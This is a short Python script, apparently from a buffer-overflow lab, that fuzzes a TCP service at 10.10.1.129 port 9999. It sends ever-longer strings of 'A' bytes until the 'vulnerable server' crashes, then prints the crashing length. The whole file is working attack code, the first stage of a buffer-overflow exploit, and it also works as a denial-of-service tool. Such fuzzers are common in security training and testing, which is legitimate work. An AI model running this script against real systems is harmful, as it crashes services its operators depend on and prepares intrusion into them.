#!/usr/bin/python3
import sys, socket
from time import sleep

buff = b"A" * 100

while True:
    try:
        soc = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        soc.connect(('10.10.1.129', 9999))
        pyload = buff
        soc.send(pyload)
        soc.close()
        sleep(1)
        buff += b"A" * 100
    except:
        print("Fuzzing crashed vulnerable server at %s bytes" % str(len(buff)))
        sys.exit()
